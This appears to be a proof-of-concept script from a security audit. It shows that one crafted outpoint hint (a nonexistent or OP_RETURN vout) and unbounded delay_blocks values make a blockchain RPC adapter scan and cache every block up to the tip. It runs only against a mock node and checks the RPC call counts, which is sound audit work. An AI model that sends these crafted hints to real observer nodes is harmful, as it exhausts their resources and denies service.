#!/usr/bin/env python3
"""PoC ADP-02 — the A-12 "presenter hint budget" does not bound RPC work: ONE ~100-byte hint makes the
observer download and cache every block from the hinted tx to the tip.

Slice: tools/nc_rpc_adapter.py (`_collect_wire_hints`, `build_chain_view` step 4, `_find_spender_cold`
step 3, `_block_cache`; second vector: `recovery_delays` -> `maturity_heights`).

Vector A (block scan): `{"txid": <any old confirmed txid>, "vout": <index that does not exist or is an
OP_RETURN>}` is a syntactically valid outpoint hint. `gettxout` answers `null` (a real node answers `null`
for spent, unspendable AND non-existent outputs alike), no mempool tx spends it, so `_find_spender_cold`
falls through to `for h in range(created_height, tip_height + 1): getblock(hash, 2)` — one verbose
`getblock` per block since the hinted tx, every result kept forever in `_block_cache`. Nothing in
`max_hint_names / max_hint_txids / max_hint_outpoints / max_hint_blocks / max_spend_hops` limits it; the
work is O(tip_height - created_height) per presentation, i.e. the whole chain for an early tx.

Vector B (maturity MTP fan-out): every distinct `delay_blocks` value found in the wire object (no count
limit, values up to 525600) is crossed with every confirmed 0x0c/0x13 `SLNK` tx in the view; each resulting
height costs `getblockhash` + `getblockheader`. A 0x0c frame tx costs the presenter one standard OP_RETURN tx.

Reachability: vector A needs no attacker transaction at all (any old txid on chain, e.g. a block-1 coinbase);
vector B needs one ordinary tx carrying `OP_RETURN SLNK 0x0c <32B>` (standard 42-byte data carrier).
SPEC-02 §4(5) calls the recheck "bounded", §6.2 requires scanners to "index tracked outpoints first", and the
adapter header advertises "bounded presenter hint budgets (A-12)".
"""
from __future__ import annotations

import sys
from pathlib import Path

sys.dont_write_bytecode = True
sys.path.insert(0, str(Path(__file__).resolve().parent))

from adapter_poc_kit import MockNode, banner, coin_tx, k, observer, sl, sv, tx_json, verifier  # noqa: E402


def chain_with_old_tx(blocks_after: int):
    node = MockNode(start_height=5)
    _sk, pk = k.key("adp02-anyone")
    old_raw = coin_tx(k.p2wpkh_spk(pk))              # some third party's old coin, 1 output (vout 0), unspent
    node.mine([old_raw])                             # confirmed at height 6
    for _ in range(blocks_after):
        node.mine([])
    return node, tx_json(old_raw)["txid"]


def scan_cost(blocks_after: int, wire: list) -> tuple[int, int, dict]:
    node, old_txid = chain_with_old_tx(blocks_after)
    obs = observer(node)
    node.calls.clear()
    cv = obs.build_chain_view(wire_objects=[w(old_txid) for w in wire])
    assert verifier().check_chain_observation(sv.ChainView(cv)) is None
    return node.calls["getblock"], len(obs._block_cache), dict(node.calls)


def main() -> int:
    banner("ADP-02  one presenter hint -> O(chain) verbose getblock calls + unbounded _block_cache (A-12 budget does not apply)")

    # ---- Vector A
    ctl_blocks, ctl_cache, ctl_calls = scan_cost(1500, [lambda t: {"txid": t, "vout": 0}])       # real, unspent outpoint
    print(f"[control] hint = existing unspent outpoint (old_txid, 0), tip-created=1500: getblock calls={ctl_blocks}, cached blocks={ctl_cache}")
    print(f"          all RPCs: {ctl_calls}")
    a1_blocks, a1_cache, a1_calls = scan_cost(1500, [lambda t: {"txid": t, "vout": 7}])        # vout index that does not exist
    a2_blocks, a2_cache, _ = scan_cost(3000, [lambda t: {"txid": t, "vout": 7}])
    print(f"[attack]  hint = (old_txid, 7) [no such output], tip-created=1500: getblock calls={a1_blocks}, cached blocks={a1_cache}")
    print(f"          all RPCs: {a1_calls}")
    print(f"[attack]  same hint, tip-created=3000:                              getblock calls={a2_blocks}, cached blocks={a2_cache}")
    print("          -> cost is exactly (tip_height - created_height + 1); no adapter parameter caps it.")
    vec_a = (ctl_blocks == 0 and a1_blocks == 1501 and a1_cache == 1501 and a2_blocks == 3001 and a2_cache == 3001)

    # ---- Vector B
    node = MockNode(start_height=5)
    sk, pk = k.key("adp02-attacker")
    fund = coin_tx(k.p2wpkh_spk(pk))
    node.mine([fund])
    from adapter_poc_kit import spend_p2wpkh
    frame_tx = spend_p2wpkh(fund, 0, sk, pk, [(0, sl.encode_opreturn(0x0C, "33" * 32)), (4_000_000, k.p2wpkh_spk(pk))])
    node.mine([frame_tx])                             # attacker's own tx with a 0x0c SLNK frame
    for _ in range(2500):
        node.mine([])
    frame_txid = tx_json(frame_tx)["txid"]

    def fanout(n_delays: int) -> int:
        obs = observer(node)
        node.calls.clear()
        wire = {"anchor_txid": frame_txid,
                "x": [{"mode": "dual_party_delayed", "delay_blocks": d} for d in range(1, n_delays + 1)]}
        obs.build_chain_view(wire_objects=[wire])
        return node.calls["getblockhash"] + node.calls["getblockheader"]

    # Vector A again, with an outpoint that EXISTS but is an unspendable OP_RETURN (never in the UTXO set)
    obs_o = observer(node)
    node.calls.clear()
    obs_o.build_chain_view(wire_objects=[{"txid": frame_txid, "vout": 0}])
    a3_blocks = node.calls["getblock"]
    print()
    print(f"[attack]  hint = (frame_txid, 0) [an OP_RETURN output], tip-created=2500:  getblock calls={a3_blocks}")

    b_ctl = fanout(1)
    b_att = fanout(2000)
    print(f"[control] 1 delay_blocks value  + 1 confirmed 0x0c tx: getblockhash+getblockheader calls={b_ctl}")
    print(f"[attack]  2000 delay_blocks values (~90 KiB of JSON) + the same tx: getblockhash+getblockheader calls={b_att}")
    vec_b = b_att >= b_ctl + 2 * 1999 and a3_blocks == 2501

    print()
    if vec_a and vec_b:
        print("[CONFIRMED] ADP-02: a single outpoint hint forces a full verbose block scan from the hinted tx to the tip "
              "(1501 / 3001 getblock calls, all cached in memory), and unbounded delay_blocks hints add 2 RPCs per value; "
              "neither is limited by the A-12 hint budgets.")
        return 0
    print("[NOT REPRODUCED] ADP-02", vec_a, vec_b)
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
